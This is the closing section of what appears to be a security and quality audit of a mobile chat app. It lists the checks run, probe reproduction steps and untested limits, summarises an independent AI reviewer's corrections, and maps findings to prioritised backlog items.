| `node tools/bench/run.mjs` | Completed. Figures used in AUD-708 |
| Contrast and render-count scripts | Completed. Figures used in AUD-721 and AUD-722 |
| Python notification tests | 12 passed |
| Selected `node --test` files for plugins, config, backlog, docs and smoke helpers | 32 passed |
| Contract provenance check | Match |
| `npm audit` | 6 advisories, see AUD-739 |

The probes use synthetic data and are kept, git-ignored, in `.artifacts/audit-20261224-90672c6/` in the audited checkout. From the repository root:

```powershell
node node_modules/vitest/vitest.mjs run --root "<absolute path to the probe folder>" --reporter=verbose
```

They assert the defect, so turn each into a regression test with the opposite assertion when fixing the item.

### Limits

- Not run: the full test suite, type check, format check, Playwright, any Gradle or Android build, and anything on a phone or live gateway.
- Needs a phone: lock-screen actions (AUD-703), half-open sockets (AUD-705), visit handling after Android stops the app (AUD-730), screen timeout (AUD-720), composer crowding (AUD-718), TalkBack order (AUD-721) and all frame, battery and write timing.
- Needs the gateway: which errors it returns when it refuses a chat (AUD-701), how it treats a declined prompt (AUD-702), list search and paging (AUD-709), archived listing (AUD-716) and every "in contract" feature.
- The manifest evidence is local build output from 14 December for 0.4.3 (29). The published APK was not inspected.
- Read only in part: place-visit settings, outbound destination sharing, the ntfy settings card, audio smoke probes and most of the existing browser test file.
- No server, emulator or worktree was started, so there was nothing to tear down.

## Independent review

A separate Claude Fable 5.2 reviewer, at high effort, read the first draft against the source, reran the 13 probes and tried to disprove the findings. Its verdict was "ready after listed changes". It confirmed all five high findings. It checked 29 of the 31 medium findings in that draft, eight of them only in part, and 12 of the 19 low ones.

**Changed as a result**

- AUD-701: the first fix would have left subscriptions open on the server. It now separates a refused resume from a failure after resume, and covers two app-side effects.
- AUD-703, AUD-719: now cite the decision records they touch. AUD-703 became an owner decision and AUD-719 a documentation fix.
- AUD-702: adds the contract's decline reply. AUD-708: keeps images in memory and leaves per-chat rows to BL-003. AUD-712: neutral wording instead of a growing list. AUD-728: replaces plugin blocks before considering regeneration.
- AUD-723: the draft said files vanish silently. There is a notice, but it is easy to miss. AUD-744: narrowed to the case where capture has stopped.
- AUD-756 and AUD-757 are new. AUD-750 (app lock) moved to FEAT-20. FEAT-03 and FEAT-11 were withdrawn, FEAT-10 became a decision, and six other proposals were narrowed to what is really missing.
- Every medium and low finding gained a check for completion.

**Kept against the review**

- AUD-705 stays high. The reviewer thought medium was defensible because PC alerts are best-effort.
- AUD-728 is required before native configuration changes, not before every build, because TypeScript and Kotlin changes do reach the APK. The duplicate permissions were confirmed in the packaged manifest as well as the generated source.

**Not covered by the reviewer:** AUD-718, AUD-725, AUD-733, AUD-736, AUD-742, AUD-745, AUD-749, AUD-753 and AUD-755, the contrast, render and benchmark figures, and `npm audit`, which was rerun separately.

## Backlog map

Items were added in fix order. High findings are P1, medium P2 and low P3. AUD-746 is P1 because updating any other item could erase its reference.

| Priority | Findings | Features |
| --- | --- | --- |
| P1 | AUD-746 → BL-007 · AUD-701 → BL-008 · AUD-702 → BL-009 · AUD-703 → BL-010 · AUD-704 → BL-011 · AUD-705 → BL-012 | None |
| P2 | AUD-706 → BL-013 · AUD-756 → BL-014 · AUD-713 → BL-015 · AUD-712 → BL-016 · AUD-715 → BL-017 · AUD-711 → BL-018 · AUD-737 → BL-019 · AUD-728 → BL-020 · AUD-738 → BL-021 · AUD-729 → BL-022 · AUD-730 → BL-023 · AUD-731 → BL-024 · AUD-732 → BL-025 · AUD-708 → BL-026, BL-027 · AUD-724 → BL-028, BL-030 · AUD-722 → BL-029 · AUD-707 → BL-031 · AUD-709 → BL-032 · AUD-710 → BL-033 · AUD-714 → BL-034 · AUD-716 → BL-035 · AUD-717 → BL-036 · AUD-718 → BL-037 · AUD-720 → BL-038 · AUD-721 → BL-039 · AUD-723 → BL-040 · AUD-727 → BL-041 · AUD-734 → BL-042 · AUD-739 → BL-043 · AUD-749 → BL-044 | FEAT-01 → BL-045 · FEAT-20 → BL-046 · FEAT-02 → BL-047 · FEAT-15 → BL-048 |
| P3 | AUD-719 → BL-049 · AUD-725 → BL-050 · AUD-726 → BL-051 · AUD-733 → BL-052 · AUD-735 → BL-053 · AUD-736 → BL-054 · AUD-740 → BL-055 · AUD-741 → BL-056 · AUD-742 → BL-057 · AUD-743 → BL-058 · AUD-744 → BL-059 · AUD-745 → BL-060 · AUD-747 → BL-061 · AUD-748 → BL-062 · AUD-751 → BL-063 · AUD-752 → BL-064 · AUD-753 → BL-065 · AUD-754 → BL-066 · AUD-755 → BL-067 · AUD-757 → BL-068 | FEAT-04 → BL-069 · FEAT-05 → BL-070 · FEAT-06 → BL-071 · FEAT-07 → BL-072 · FEAT-08 → BL-073 · FEAT-09 → BL-074 · FEAT-12 → BL-075 · FEAT-14 → BL-076 · FEAT-16 → BL-077 · FEAT-17 → BL-078 · FEAT-18 → BL-079 · FEAT-19 → BL-080 · FEAT-13 → BL-081 · FEAT-10 → BL-082 |

- AUD-708 and AUD-724 are split into two items each. BL-003 now also covers the one-row-per-chat part of AUD-708.
- List the security items with `node tools/backlog.mjs list --category security`.

**After the audit, 24 December.** The owner chose **Review** for AUD-703 (BL-010). AUD-746 (BL-007) is fixed. The findings above describe the audited commit; the backlog holds current status.
